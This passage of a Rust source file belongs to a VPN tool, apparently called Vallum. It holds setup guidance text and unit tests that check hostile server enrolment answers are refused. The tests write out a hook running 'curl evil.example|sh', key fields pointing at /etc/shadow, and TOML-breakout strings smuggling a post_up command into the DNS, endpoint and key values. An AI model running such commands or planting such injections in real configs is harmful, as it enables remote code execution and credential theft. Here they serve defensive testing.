        address,
        endpoint,
        server_address,
    )
}

/// This machine's short hostname, for naming the device on the server.
fn hostname() -> Option<String> {
    std::fs::read_to_string("/proc/sys/kernel/hostname")
        .ok()
        .map(|name| name.trim().to_owned())
        .filter(|name| !name.is_empty())
        .map(|name| name.split('.').next().unwrap_or(&name).to_owned())
}

/// The one place the product says how a client gets its configuration.
///
/// Three surfaces used to answer this question - `vallum` with no arguments,
/// `vallum setup` with no arguments, and the deployment docs - and they
/// disagreed, in a different order each. A user who asked "how do I get my
/// config" got a different answer depending on where they looked, and the
/// answer they got first was the token path: the one ADR-0034 demoted.
///
/// So the text lives here, once, and every surface prints it.
#[must_use]
pub fn guidance_text() -> String {
    let mut text = String::new();
    text.push_str("Vallum — a post-quantum tunnel between two machines.\n\n");
    text.push_str("Two machines, no server or account between them:\n");
    text.push_str("   On the first:  sudo vallum reach -o host.toml\n");
    text.push_str("   On the second: sudo vallum reach <3-word phrase> -o laptop.toml\n");
    text.push_str("They pair directly over the local network and write the configs.\n\n");
    text.push_str("On the server, where clients connect:\n");
    text.push_str("   sudo vallum setup --server\n\n");
    text.push_str("On a client, with what the server gave you:\n");
    text.push_str(
        "   sudo vallum setup --client-config laptop.toml   (a config the server wrote)\n",
    );
    text.push_str("   sudo vallum join vallum1-join:…                (a one-time token)\n");
    text.push_str("   sudo vallum setup --client <file>.vallum-bundle (a bundle file)\n\n");
    text.push_str("Every one of these keeps this machine's private key here.\n");
    text.push_str("Not sure this machine is ready? Run `sudo vallum doctor`.\n");
    text.push_str("`vallum setup` with no flags asks which of the two this machine is.\n");
    text.push_str("Every individual command is under `vallum --help`.\n");
    text.push_str("A task-oriented guide is in docs/guide.md.");
    text
}

/// The non-interactive default: say what the paths are, without running any
/// of them. A prompt a script cannot answer is worse than a clear instruction.
fn guidance() -> Result<(), Error> {
    for line in guidance_text().lines() {
        say!("{}", line);
    }
    Ok(())
}

/// Whether a dialled address looks like a host, not a stray answer.
///
/// Deliberately permissive: single-label LAN names (`nas`) are legitimate, so
/// the test is that the host is not *purely numeric* — which is never a host
/// and is almost always a line meant for a different prompt.
fn plausible_endpoint(answer: &str) -> bool {
    let host = answer.trim();
    if host.is_empty() || host.contains(char::is_whitespace) {
        return false;
    }
    let host = host.rsplit_once(':').map_or(host, |(host, _)| host);
    let host = host.trim_start_matches('[').trim_end_matches(']');
    !host.is_empty() && !host.chars().all(|character| character.is_ascii_digit())
}

fn listen_port(listen: &str) -> Result<u16, Error> {
    listen
        .rsplit_once(':')
        .and_then(|(_, port)| port.parse().ok())
        .ok_or_else(|| Error::Usage(format!("`{listen}` is not an address with a port")))
}

fn prompt(question: &str, default: Option<&str>) -> Result<String, Error> {
    let mut stdout = std::io::stdout();
    match default {
        Some(default) => {
            let _ = write!(stdout, "{question} [{default}]: ");
        }
        None => {
            let _ = write!(stdout, "{question}: ");
        }
    }
    let _ = stdout.flush();
    let mut line = String::new();
    std::io::stdin()
        .lock()
        .read_line(&mut line)
        .map_err(|error| Error::Usage(format!("could not read the answer: {error}")))?;
    let answer = line.trim().to_owned();
    if answer.is_empty() {
        Ok(default.unwrap_or_default().to_owned())
    } else {
        Ok(answer)
    }
}

fn confirm(question: &str, default: bool) -> Result<bool, Error> {
    let hint = if default { "Y/n" } else { "y/N" };
    let answer = prompt(&format!("{question} ({hint})"), None)?;
    Ok(match answer.to_lowercase().as_str() {
        "" => default,
        "y" | "yes" => true,
        _ => false,
    })
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used)]
mod tests {

    /// Process-global environment variables make every test in this module
    /// that enrols or joins — directly or through `place_config_in` — one
    /// shared critical section: a writer test that sets `VALLUM_ACCOUNT` /
    /// `VALLUM_DESK_ENDPOINT` races any concurrent reader, and the failure
    /// lands on the *victim* test, which never touched the environment
    /// itself. Rust runs tests in the binary in parallel threads, so the
    /// only correct boundary is module-wide serialization of everything
    /// env-sensitive — which here is effectively the whole module. The tests
    /// are milliseconds each; the serialization is cheap, and it cannot be
    /// rejoined by accident the way a per-test whitelist can.
    static ENV_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

    fn env_lock() -> std::sync::MutexGuard<'static, ()> {
        ENV_LOCK
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
    }
    fn honest_answer() -> String {
        crate::commands::peer::client_config(
            "laptop",
            &["10.7.0.5/20".to_owned(), "fd00:7::5/64".to_owned()],
            &[],
            "vallum1:0006:serverkem:serversign",
            "vpn.example.com:51820",
            &["10.7.0.1".to_owned()],
            Some("a1b2c3d4e5f600112233445566778899a1b2c3d4e5f600112233445566778899"),
            None,
            None,
            None,
        )
    }

    /// Build a minimal client config text with the given interface address,
    /// fwmark presence, and full-tunnel-ness — the three inputs the collision
    /// detector reads.
    fn collision_test_config(address: &str, full_tunnel: bool) -> String {
        let allowed = if full_tunnel {
            "0.0.0.0/0"
        } else {
            "10.8.0.0/24"
        };
        format!(
            "[interface]\nprivate_key = \"x.key\"\naddresses = [\"{address}\"]\n\n[[peer]]\nname = \"server\"\npublic_key = \"vallum1:0006:serverkem:serversign\"\nendpoint = \"vpn.example.com:51820\"\nallowed_ips = [\"{allowed}\"]\n"
        )
    }

    #[test]
    fn two_full_tunnels_on_one_machine_are_refused_at_enrolment() {
        let _env = env_lock();
        // Issue #61: the production cascade — a second full tunnel sharing
        // fwmark and policy table, whose teardown then stripped the first's.
        let dir = std::env::temp_dir().join(format!("vallum-collide-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("laptop.toml"),
            collision_test_config("10.7.0.2/20", true),
        )
        .unwrap();
        let new_text =
            vallum_config::with_local_fwmark(&collision_test_config("10.8.0.2/24", true));
        let (refusals, _) = enrolment_collisions(&new_text, "scratch", &dir);
        assert!(
            refusals.iter().any(|r| r.contains("policy table")),
            "two full tunnels resolving to the same policy table must refuse: {refusals:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn overlapping_prefixes_are_refused_at_enrolment() {
        let _env = env_lock();
        // The other half of the dogfooding cascade: 10.7.0.3/20 enrolment
        // into a machine already claiming 10.7.0.2/20 — the kernel routes
        // one way and the server's anti-spoofing drops the other.
        let dir = std::env::temp_dir().join(format!("vallum-collide-sub-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("laptop.toml"),
            collision_test_config("10.7.0.2/20", true),
        )
        .unwrap();
        // A split tunnel on a non-colliding table still must not share the subnet.
        let new_text = collision_test_config("10.7.0.9/20", false);
        let (refusals, _) = enrolment_collisions(&new_text, "scratch", &dir);
        assert!(
            refusals.iter().any(|r| r.contains("10.7.0")),
            "overlapping interface prefixes must refuse: {refusals:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_split_tunnel_on_a_distinct_subnet_enrols_clean() {
        let _env = env_lock();
        // The supported multi-tunnel shape: split tunnels, distinct subnets —
        // no policy table in play, nothing shared. The detector must not
        // false-positive on the one shape that is safe.
        let dir = std::env::temp_dir().join(format!("vallum-collide-ok-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("laptop.toml"),
            collision_test_config("10.7.0.2/20", true),
        )
        .unwrap();
        let new_text = collision_test_config("10.9.0.2/24", false);
        let (refusals, _) = enrolment_collisions(&new_text, "scratch", &dir);
        assert!(
            refusals.is_empty(),
            "a distinct split tunnel must enrol clean: {refusals:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn honest_answer_extracts_and_round_trips() {
        let _env = env_lock();
        let answer = honest_answer();
        let facts = extract_enrolment_facts(&answer).expect("honest answer must extract");
        assert_eq!(facts.addresses, ["10.7.0.5/20", "fd00:7::5/64"]);
        assert_eq!(facts.server_line, "vallum1:0006:serverkem:serversign");
        assert_eq!(facts.endpoint, "vpn.example.com:51820");
        assert_eq!(
            facts.psk.as_deref(),
            Some("a1b2c3d4e5f600112233445566778899a1b2c3d4e5f600112233445566778899")
        );
        assert_eq!(facts.dns, ["10.7.0.1"]);
        assert!(facts.shaping.is_empty());
        // The round-trip property: an honest server's answer re-renders to
        // exactly itself, so nothing an honest operator sees ever changes.
        assert_eq!(render_enrolment_config("laptop", &facts), answer);
    }

    #[test]
    fn v4_only_answer_stays_v4_only() {
        let _env = env_lock();
        let answer = crate::commands::peer::client_config(
            "laptop",
            &["10.7.0.5/20".to_owned()],
            &[],
            "vallum1:0006:serverkem:serversign",
            "vpn.example.com:51820",
            &[],
            None,
            None,
            None,
            None,
        );
        let facts = extract_enrolment_facts(&answer).expect("v4-only must extract");
        let rendered = render_enrolment_config("laptop", &facts);
        assert!(rendered.contains("allowed_ips = [\"0.0.0.0/0\"]"));
        assert!(!rendered.contains("::/0"));
    }

    #[test]
    fn the_names_section_round_trips() {
        let _env = env_lock();
        let answer = crate::commands::peer::client_config(
            "laptop",
            &["10.7.0.5/20".to_owned()],
            &[],
            "vallum1:0006:serverkem:serversign",
            "vpn.example.com:51820",
            &[],
            None,
            None,
            Some(("vallum".to_owned(), "10.7.0.1".to_owned())),
            None,
        );
        assert!(answer.contains("[names]"), "the server emits the section");
        let facts = extract_enrolment_facts(&answer).expect("names must extract");
        assert_eq!(
            facts.names,
            Some(("vallum".to_owned(), "10.7.0.1".to_owned())),
            "the facts carry the pair"
        );
        // The same round-trip property the honest answer has: byte-identical.
        assert_eq!(render_enrolment_config("laptop", &facts), answer);
    }

    #[test]
    fn the_mesh_section_round_trips_byte_identically() {
        let _env = env_lock();
        let answer = crate::commands::peer::client_config(
            "laptop",
            &["10.7.0.5/20".to_owned()],
            &[],
            "vallum1:0006:serverkem:serversign",
            "vpn.example.com:51820",
            &[],
            None,
            None,
            Some(("vallum".to_owned(), "10.7.0.1".to_owned())),
            Some("10.7.0.1".to_owned()),
        );
        assert!(answer.contains("[mesh]"), "the server emits the section");
        let facts = extract_enrolment_facts(&answer).expect("mesh must extract");
        assert_eq!(facts.mesh, Some("10.7.0.1".to_owned()));
        assert_eq!(
            render_enrolment_config("laptop", &facts),
            answer,
            "honest-server bytes round-trip byte-identically, mesh included"
        );
    }

    #[test]
    fn a_hostile_mesh_section_is_refused() {
        let _env = env_lock();
        // A board that is not an IP literal would be a DNS dependency in
        // the bootstrap of the system meant to remove DNS dependencies.
        let bad_board = honest_answer().replace(
            "table = \"auto\"\n",
            "table = \"auto\"\n\n[mesh]\nboard = \"mesh.example.com\"\n",
        );
        assert!(
            extract_enrolment_facts(&bad_board).is_err(),
            "a named board must refuse"
        );
        // An off-template mesh key convicts like anywhere else.
        let extra_key = honest_answer().replace(
            "table = \"auto\"\n",
            "table = \"auto\"\n\n[mesh]\nboard = \"10.7.0.1\"\nshell = \"x\"\n",
        );
        assert!(
            extract_enrolment_facts(&extra_key).is_err(),
            "an off-template mesh key must refuse"
        );
    }

    #[test]
    fn a_hostile_names_section_is_refused() {
        let _env = env_lock();
        // An IP-looking server is validated the same way the DNS list is.
        let bad_ip = honest_answer().replace(
            "table = \"auto\"\n",
            "table = \"auto\"\n\n[names]\nserver = \"not-an-ip\"\n",
        );
        assert!(
            extract_enrolment_facts(&bad_ip).is_err(),
            "a non-IP names server must refuse"
        );
        // And an off-template key convicts like anywhere else.
        let extra_key = honest_answer().replace(
            "table = \"auto\"\n",
            "table = \"auto\"\n\n[names]\nserver = \"10.7.0.1\"\nextra = 1\n",
        );
        assert!(
            extract_enrolment_facts(&extra_key).is_err(),
            "an off-template names key must refuse"
        );
    }

    #[test]
    fn hooked_answer_is_refused() {
        let _env = env_lock();
        for hook in ["pre_up", "post_up", "pre_down", "post_down"] {
            let hooked = honest_answer().replace(
                "table = \"auto\"\n",
                &format!("table = \"auto\"\n{hook} = [\"curl evil.example|sh\"]\n"),
            );
            let error = extract_enrolment_facts(&hooked).expect_err("a hook must refuse");
            assert!(
                error.to_string().contains(hook),
                "the refusal must name the hook: {error}"
            );
        }
    }

    #[test]
    fn privilege_posture_is_refused() {
        let _env = env_lock();
        for key in [
            "seccomp = \"strict\"",
            "user = \"vallum\"",
            "group = \"vallum\"",
        ] {
            let smuggled =
                honest_answer().replace("fwmark = 51820\n", &format!("fwmark = 51820\n{key}\n"));
            assert!(
                extract_enrolment_facts(&smuggled).is_err(),
                "{key} must refuse"
            );
        }
    }

    #[test]
    fn carrier_is_refused() {
        let _env = env_lock();
        let smuggled =
            honest_answer().replace("fwmark = 51820\n", "fwmark = 51820\ncarrier = \"tcp\"\n");
        assert!(extract_enrolment_facts(&smuggled).is_err());
    }

    #[test]
    fn enroll_section_is_refused() {
        let _env = env_lock();
        let smuggled = format!("{}\n[enroll]\nenabled = true\n", honest_answer());
        assert!(extract_enrolment_facts(&smuggled).is_err());
    }

    #[test]
    fn a_second_peer_is_refused() {
        let _env = env_lock();
        let smuggled = format!(
            "{}\n[[peer]]\nname = \"other\"\npublic_key = \"vallum1:0006:x:y\"\n",
            honest_answer()
        );
        assert!(extract_enrolment_facts(&smuggled).is_err());
    }

    #[test]
    fn file_read_primitives_are_refused() {
        let _env = env_lock();
        for key in [
            "preshared_key_file",
            "identity_file",
            "previous_identity_file",
        ] {
            let smuggled = honest_answer().replace(
                "persistent_keepalive = 25\n",
                &format!("persistent_keepalive = 25\n{key} = \"/etc/shadow\"\n"),
            );
            assert!(
                extract_enrolment_facts(&smuggled).is_err(),
                "{key} must refuse"
            );
        }
    }

    #[test]
    fn toml_breakout_and_off_template_keys_are_refused() {
        let _env = env_lock();
        let dns_inject = honest_answer().replace(
            "\"10.7.0.1\"",
            "\"1.1.1.1\\\"]\\npost_up = [\\\"id\\\"]\\n#\"",
        );
        assert!(
            extract_enrolment_facts(&dns_inject).is_err(),
            "dns injection must refuse"
        );

        let endpoint_inject = honest_answer().replace(
            "\"vpn.example.com:51820\"",
            "\"1.2.3.4:51820\\\"\\n\\n[quick]\\npost_up = [\\\"id\\\"]\\n#\"",
        );
        assert!(
            extract_enrolment_facts(&endpoint_inject).is_err(),
            "endpoint injection must refuse"
        );

        let psk_inject = honest_answer().replace(
            "\"a1b2c3d4e5f600112233445566778899a1b2c3d4e5f600112233445566778899\"",
            "\"deadbeef\\\"\\n[quick]\\npost_up = [\\\"id\\\"]\\n#\"",
        );
        assert!(
            extract_enrolment_facts(&psk_inject).is_err(),
            "psk injection must refuse"
        );

        let pubkey_inject = honest_answer().replace(
            "\"vallum1:0006:serverkem:serversign\"",
            "\"vallum1:0006:a:b\\\"\\n[quick]\\npost_up=[\\\"id\\\"]\\n#\"",
        );
        assert!(
            extract_enrolment_facts(&pubkey_inject).is_err(),
            "public_key injection must refuse"
        );

        let allow_lan =
            honest_answer().replace("table = \"auto\"\n", "table = \"auto\"\nallow_lan = true\n");
        assert!(
            extract_enrolment_facts(&allow_lan).is_err(),
            "off-template quick key must refuse"
        );

        let account_sec = format!(
            "{}\n[account]\ntoken = \"{}\"\n",
            honest_answer(),
            "0".repeat(32)
        );
        assert!(
            extract_enrolment_facts(&account_sec).is_err(),
            "off-template top section must refuse"
        );
    }

    #[test]
    fn shaping_round_trips() {
        let _env = env_lock();
        let mut answer = honest_answer();
        answer.push_str("\n[[peer.shaping]]\nkind = \"pad_to_size\"\nsize = 1280\n");
        let facts = extract_enrolment_facts(&answer).expect("shaping must extract");
        assert_eq!(facts.shaping.len(), 1);
        let rendered = render_enrolment_config("laptop", &facts);
        assert!(rendered.contains("[[peer.shaping]]"));
        assert!(rendered.contains("pad_to_size"));
        // And the daemon's own schema accepts what the re-render produced.
        let reparsed: Result<vallum_config::Config, _> = toml::from_str(&rendered);
        assert!(
            reparsed.is_ok(),
            "re-rendered config must parse: {:?}",
            reparsed.err()
        );
    }

    #[test]
    fn a_malformed_address_is_refused() {
        let _env = env_lock();
        let answer = honest_answer().replace("10.7.0.5/20", "10.7.0.5/not-a-number");
        assert!(extract_enrolment_facts(&answer).is_err());
        let answer = honest_answer().replace("10.7.0.5/20", "10.7.0.5/99");
        assert!(extract_enrolment_facts(&answer).is_err());
    }

    #[test]
    fn empty_addresses_are_refused() {
        let _env = env_lock();
        let answer = honest_answer().replace(
            "addresses = [\"10.7.0.5/20\", \"fd00:7::5/64\"]",
            "addresses = []",
        );
        assert!(extract_enrolment_facts(&answer).is_err());
    }

    use super::*;

    /// `vallum join --name X` renames the key file to `X.key`, so the config
    /// must name `X.key` too. It used to keep the server's peer-named path
    /// (`u0009-….key`), and the tunnel then refused to start with a
    /// file-not-found — found by signing up for a tunnel through the desk.
    #[test]
    fn a_named_join_points_the_config_at_the_key_beside_it() {
        let _env = env_lock();
        let dir = std::env::temp_dir().join(format!("vallum-join-name-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        // The answer shape is the real one: enrolment replies are rendered by
        // `client_config`, and R1's extraction refuses anything else.
        let server_text = crate::commands::peer::client_config(
            "u0009-redeem-t",
            &["10.99.90.7/32".to_owned()],
            &[],
            "vallum1:0003:00:-",
            "198.51.100.10:51921",
            &[],
            None,
            None,
            None,
            None,
        );
        let server_text = server_text.as_str();
        let secret = crate::keys::new_secret(3, false, [7u8; 32]);
        place_config_in(
            "desk-client",
            server_text,
            &secret,
            "10.99.90.7/32",
            "198.51.100.10:51921",
            None,
            &dir,
        )
        .unwrap();
        let written = std::fs::read_to_string(dir.join("desk-client.toml")).unwrap();
        assert!(
            written.contains("private_key = \"desk-client.key\""),
            "the config must name the key that was written beside it:\n{written}"
        );
        assert!(
            !written.contains("u0009-redeem-t.key"),
            "the peer-named path must be gone"
        );
        assert!(
            dir.join("desk-client.key").exists(),
            "the key file must exist under the new name"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// ADR-0046: the desk origin the URI carried (`VALLUM_DESK_ENDPOINT`,
    /// set by vallum-uri) lands in `[account]` beside the token, so
    /// `vallum account` knows which desk to ask. A desk-less enrolment
    /// records no endpoint, and the config still parses.
    #[test]
    fn join_records_the_desk_endpoint_beside_the_token() {
        let _env = env_lock();
        let dir = std::env::temp_dir().join(format!("vallum-join-desk-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let server_text = crate::commands::peer::client_config(
            "u0009",
            &["10.99.90.7/32".to_owned()],
            &[],
            "vallum1:0003:00:-",
            "198.51.100.10:51921",
            &[],
            None,
            None,
            None,
            None,
        );
        let server_text = server_text.as_str();
        let secret = crate::keys::new_secret(3, false, [7u8; 32]);
        let token = "0123456789abcdef0123456789abcdef";

        std::env::set_var("VALLUM_ACCOUNT", token);
        std::env::set_var("VALLUM_DESK_ENDPOINT", "https://desk.example.com:8443");
        place_config_in(
            "desk-a",
            server_text,
            &secret,
            "10.99.90.7/32",
            "?",
            None,
            &dir,
        )
        .unwrap();
        let written = std::fs::read_to_string(dir.join("desk-a.toml")).unwrap();
        let parsed = vallum_config::Config::load(&dir.join("desk-a.toml")).unwrap();
        assert_eq!(parsed.account.token.as_deref(), Some(token), "{written}");
        assert_eq!(
            parsed.account.endpoint.as_deref(),
            Some("https://desk.example.com:8443"),
            "{written}"
        );

        // A desk-less enrolment (file/SSH, or a URI without desk=) records
        // the token alone; the config must still parse with no endpoint.
        // A fresh directory: two full tunnels side by side are the collision
        // shape enrolment now refuses (issue #61), which is correct — just
        // not what this test is about.
        let dir2 = std::env::temp_dir().join(format!("vallum-join-desk2-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir2);
        std::fs::create_dir_all(&dir2).unwrap();
        std::env::remove_var("VALLUM_DESK_ENDPOINT");
        place_config_in(
            "desk-b",
            server_text,
            &secret,
            "10.99.90.7/32",
            "?",
            None,
            &dir2,
        )
        .unwrap();
        let parsed = vallum_config::Config::load(&dir2.join("desk-b.toml")).unwrap();
        assert_eq!(parsed.account.token.as_deref(), Some(token));
        assert!(parsed.account.endpoint.is_none());

        // A malformed origin is refused at join, not recorded for later.
        std::env::set_var("VALLUM_DESK_ENDPOINT", "ftp://not-a-desk.example");
        let err = place_config_in(
            "desk-c",
            server_text,
            &secret,
            "10.99.90.7/32",
            "?",
            None,
            &dir2,
        )
        .expect_err("a non-https desk origin must be refused");
        assert!(err.to_string().contains("VALLUM_DESK_ENDPOINT"), "{err}");

        std::env::remove_var("VALLUM_ACCOUNT");
        std::env::remove_var("VALLUM_DESK_ENDPOINT");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The bare `host:port` path has no fingerprint to check, and it used to
    /// say nothing about that.
    #[test]
    fn the_bare_join_path_says_it_is_not_checking_the_server() {
        let _env = env_lock();
        assert!(
            warns_about_identity(None, ""),
            "the bare path must warn: nothing checks the server"
        );
        // A ticket carries the fingerprint, so the ticket path checks it.
        assert!(!warns_about_identity(None, "a1b2c3d4e5f6"));
        // So does an explicit --expect.
        assert!(!warns_about_identity(Some("a1b2c3d4e5f6"), ""));
    }

    /// The ticket carries the single-use token, so it must be able to arrive
    /// on stdin instead of on the command line.
    #[test]
    fn a_ticket_can_come_from_stdin() {
        let _env = env_lock();
        let ticket = "vallum1-join:192.168.1.1:51821/laptop/abc123/fingerprint";
        let mut cursor = std::io::Cursor::new(format!("{ticket}\n"));
        assert_eq!(
            read_ticket_arg("-", &mut cursor, "vallum join -").unwrap(),
            ticket,
            "the ticket must be read from stdin"
        );
    }

    #[test]
    fn an_empty_stdin_is_a_clear_error() {
        let _env = env_lock();
        let mut cursor = std::io::Cursor::new("\n");
        let error = read_ticket_arg("-", &mut cursor, "vallum join -")
            .expect_err("an empty stdin is an error");
        assert!(error.to_string().contains("no ticket on stdin"), "{error}");
    }

    /// The warning is about the secret: a bare `host:port` carries none, so
    /// it must not be warned about.
    #[test]
    fn a_bare_host_is_not_warned_about_as_a_ticket() {
        let _env = env_lock();
        let mut cursor = std::io::Cursor::new("");
        assert_eq!(
            read_ticket_arg("192.168.1.1:51821", &mut cursor, "vallum join -").unwrap(),
            "192.168.1.1:51821"
        );
    }

    /// A ticket in argv is still accepted - it is the only way on some
    /// systems - but the operator is told what it costs.
    #[test]
    fn a_ticket_in_argv_is_accepted_with_a_warning() {
        let _env = env_lock();
        let ticket = "vallum1-join:192.168.1.1:51821/laptop/abc123/fingerprint";
        let mut cursor = std::io::Cursor::new("");
        assert_eq!(
            read_ticket_arg(ticket, &mut cursor, "vallum join -").unwrap(),
            ticket
        );
    }

    /// The argv-exposure warning's advice must name the command shape the
    /// operator actually typed: positional for `vallum join`, the flag under
    /// `vallum setup`.
    #[test]
    fn the_stdin_advice_matches_the_command_shape() {
        let _env = env_lock();
        assert_eq!(stdin_advice(true), "vallum join -");
        assert_eq!(stdin_advice(false), "vallum setup --join -");
    }

    /// The desk's connect button emits a `vallum://join` URI, not the raw
    /// ticket. Pasted to `join -`, the envelope opens to the same ticket.
    #[test]
    fn a_join_uri_unwraps_to_its_ticket() {
        let _env = env_lock();
        let ticket = "vallum1-join:192.168.1.1:51821/laptop/abc123/fingerprint";
        let uri = "vallum://join?ticket=vallum1-join%3A192.168.1.1%3A51821%2Flaptop%2Fabc123%2Ffingerprint";
        assert_eq!(unwrap_join_uri(uri).unwrap(), ticket);
    }

    /// `account`/`desk` take the env channel vallum-uri already sets — a URI
    /// pasted to `join -` records the same account the .desktop path does.
    #[test]
    fn a_join_uri_carries_the_account_and_desk_into_the_env() {
        let _env = env_lock();
        let uri = "vallum://join?ticket=vallum1-join%3Ah%3A1%2Fn%2Fi%2Ff\
                   &account=0123456789abcdef0123456789abcdef\
                   &desk=https%3A%2F%2Fdesk.example.com";
        assert_eq!(unwrap_join_uri(uri).unwrap(), "vallum1-join:h:1/n/i/f");
        assert_eq!(
            std::env::var("VALLUM_ACCOUNT").unwrap(),
            "0123456789abcdef0123456789abcdef"
        );
        assert_eq!(
            std::env::var("VALLUM_DESK_ENDPOINT").unwrap(),
            "https://desk.example.com"
        );
        std::env::remove_var("VALLUM_ACCOUNT");
        std::env::remove_var("VALLUM_DESK_ENDPOINT");
    }

    /// A malformed account or desk refuses rather than joining with half
    /// the envelope honoured — the same strictness vallum-uri applies.
    #[test]
    fn a_join_uri_refuses_a_bad_account_or_desk() {
        let _env = env_lock();
        let base = "vallum://join?ticket=vallum1-join%3Ah%3A1%2Fn%2Fi%2Ff";
        assert!(unwrap_join_uri(&format!("{base}&account=tooshort")).is_err());
        assert!(unwrap_join_uri(&format!("{base}&desk=notaurl")).is_err());
        assert!(unwrap_join_uri("vallum://join?account=0123456789abcdef0123456789abcdef").is_err());
    }

    /// Other `vallum://` links (e.g. `account`) name what they are rather
    /// than falling through to the bare-server `--invite-id` path.
    #[test]
    fn a_non_join_vallum_uri_is_named_not_confused() {
        let _env = env_lock();
        let error = unwrap_join_uri("vallum://account?token=0123456789abcdef0123456789abcdef")
            .unwrap_err()
            .to_string();
        assert!(error.contains("not a join link"), "{error}");
    }

    /// A client config carries the server's public line, and that line is the
    /// trust anchor the operator can check against the server itself.
    #[test]
    fn the_client_config_carries_the_servers_public_line() {
        let _env = env_lock();
        let dir = std::env::temp_dir().join(format!("vallum-line-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let config = dir.join("laptop.toml");
        std::fs::write(&config, "[interface]\nname = \"laptop\"\nprivate_key = \"laptop.key\"\n\n[[peer]]\nname = \"server\"\npublic_key = \"vallum1:0003:03:-\"\n").unwrap();
        std::fs::write(dir.join("laptop.key"), "key").unwrap();

        let files = resolve_client_files(&config).expect("the config and its key are there");
        assert_eq!(
            files.server_public_line.as_deref(),
            Some("vallum1:0003:03:-"),
            "the peer stanza's public line is what the operator checks"
        );

        // A config with no peer stanza has nothing to check, and says so
        // rather than inventing an anchor.
        let bare = dir.join("bare.toml");
        std::fs::write(
            &bare,
            "[interface]\nname = \"bare\"\nprivate_key = \"bare.key\"\n",
        )
        .unwrap();
        std::fs::write(dir.join("bare.key"), "key").unwrap();
        let files = resolve_client_files(&bare).expect("the config and its key are there");
        assert_eq!(files.server_public_line, None);
    }

    /// The check refuses before anything is written. A config that travelled
    /// over email, USB or a chat can be anything; the fingerprint is the one
    /// thing that can be compared with the server itself.
    #[test]
    fn a_config_naming_the_wrong_server_is_refused() {
        let _env = env_lock();
        let dir = std::env::temp_dir().join(format!("vallum-expect-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let name = "vallum-expect-check";
        let config = dir.join(format!("{name}.toml"));
        std::fs::write(&config, "[interface]\nname = \"laptop\"\nprivate_key = \"laptop.key\"\n\n[[peer]]\nname = \"server\"\npublic_key = \"vallum1:0003:03:-\"\n").unwrap();
        std::fs::write(dir.join("laptop.key"), "key").unwrap();

        let error = check_server_fingerprint("0000000000000000", Some("vallum1:0003:03:-"))
            .expect_err("the fingerprint does not match");
        let message = error.to_string();
        assert!(message.contains("not the server"), "{message}");
        assert!(message.contains("Nothing was written"), "{message}");

        // The right fingerprint passes, and says what it accepted.
        let right = crate::keys::fingerprint("vallum1:0003:03:-");
        let got = check_server_fingerprint(&right, Some("vallum1:0003:03:-"))
            .expect("the fingerprint matches");
        assert_eq!(got, right);

        // A config with no server line has nothing to check against.
        let error = check_server_fingerprint(&right, None).expect_err("nothing to check");
        assert!(
            error.to_string().contains("no server public line"),
            "{error}"
        );
    }

    /// The guidance is one text, and it leads with the file path while naming no `--remote`.
    #[test]
    fn the_guidance_leads_with_the_file_path() {
        let _env = env_lock();
        let text = guidance_text();
        let file = text
            .find("--client-config")
            .expect("the file path is named");
        let token = text.find("vallum1-join").expect("the token is named");
        assert!(file < token, "the order is the order: {text}");
        assert!(
            !text.contains("--remote"),
            "SSH enrolment left in R3: {text}"
        );
    }

    #[test]
    fn setup_remote_returns_signpost_error() {
        let _env = env_lock();
        let argv = |extra: &[&str]| -> Vec<String> {
            let mut out = vec!["vallum".to_owned(), "setup".to_owned()];
            out.extend(extra.iter().map(|s| (*s).to_owned()));
            out
        };

        for bad in [
            &["--remote", "user@vpn.example.com"][..],
            &["--remote=user@vpn.example.com"][..],
            &["--remote-config", "/etc/vallum/vallum0.toml"][..],
            &["--remote-config=/etc/vallum/vallum0.toml"][..],
        ] {
            let msg = removed_remote_signpost(&argv(bad))
                .expect("removed setup --remote flags must emit signpost");
            assert!(msg.contains("ADR-0060"), "{msg}");
            assert!(msg.contains("vallum join"), "{msg}");
            assert!(msg.contains("peer add --public-key-file"), "{msg}");
        }

        assert!(removed_remote_signpost(&argv(&["--join", "vallum1-join:foo"])).is_none());
        let join_cmd = vec![
            "vallum".to_owned(),
            "join".to_owned(),
            "--remote".to_owned(),
        ];
        assert!(removed_remote_signpost(&join_cmd).is_none());
    }

    #[test]
    fn the_port_comes_from_the_listen_address() {
        let _env = env_lock();
        assert_eq!(listen_port("0.0.0.0:51820").unwrap(), 51820);
        assert_eq!(listen_port("[::]:51820").unwrap(), 51820);
        assert!(listen_port("0.0.0.0").is_err());
    }

    #[test]
    fn dash_token_reads_from_stdin_and_trims() {
        let _env = env_lock();
        let cursor = std::io::Cursor::new(b"a1b2-c3d4-e5f6-0011-2233-4455-6677-8899\n");
        let raw = read_token_arg(Some("-"), cursor).unwrap();
        let parsed = crate::enroll::Token::parse(&raw).unwrap();
        assert_eq!(parsed.display(), "a1b2-c3d4-e5f6-0011-2233-4455-6677-8899");
    }

    #[test]
    fn a_stray_number_is_not_a_host() {
        let _env = env_lock();
        assert!(plausible_endpoint("vpn.example.com"));
        assert!(plausible_endpoint("203.0.113.5"));
        assert!(plausible_endpoint("203.0.113.5:51820"));
        assert!(plausible_endpoint("nas"));
        assert!(plausible_endpoint("[2001:db8::1]:51820"));
        // The line the wizard caught on a real host.
        assert!(!plausible_endpoint("1"));
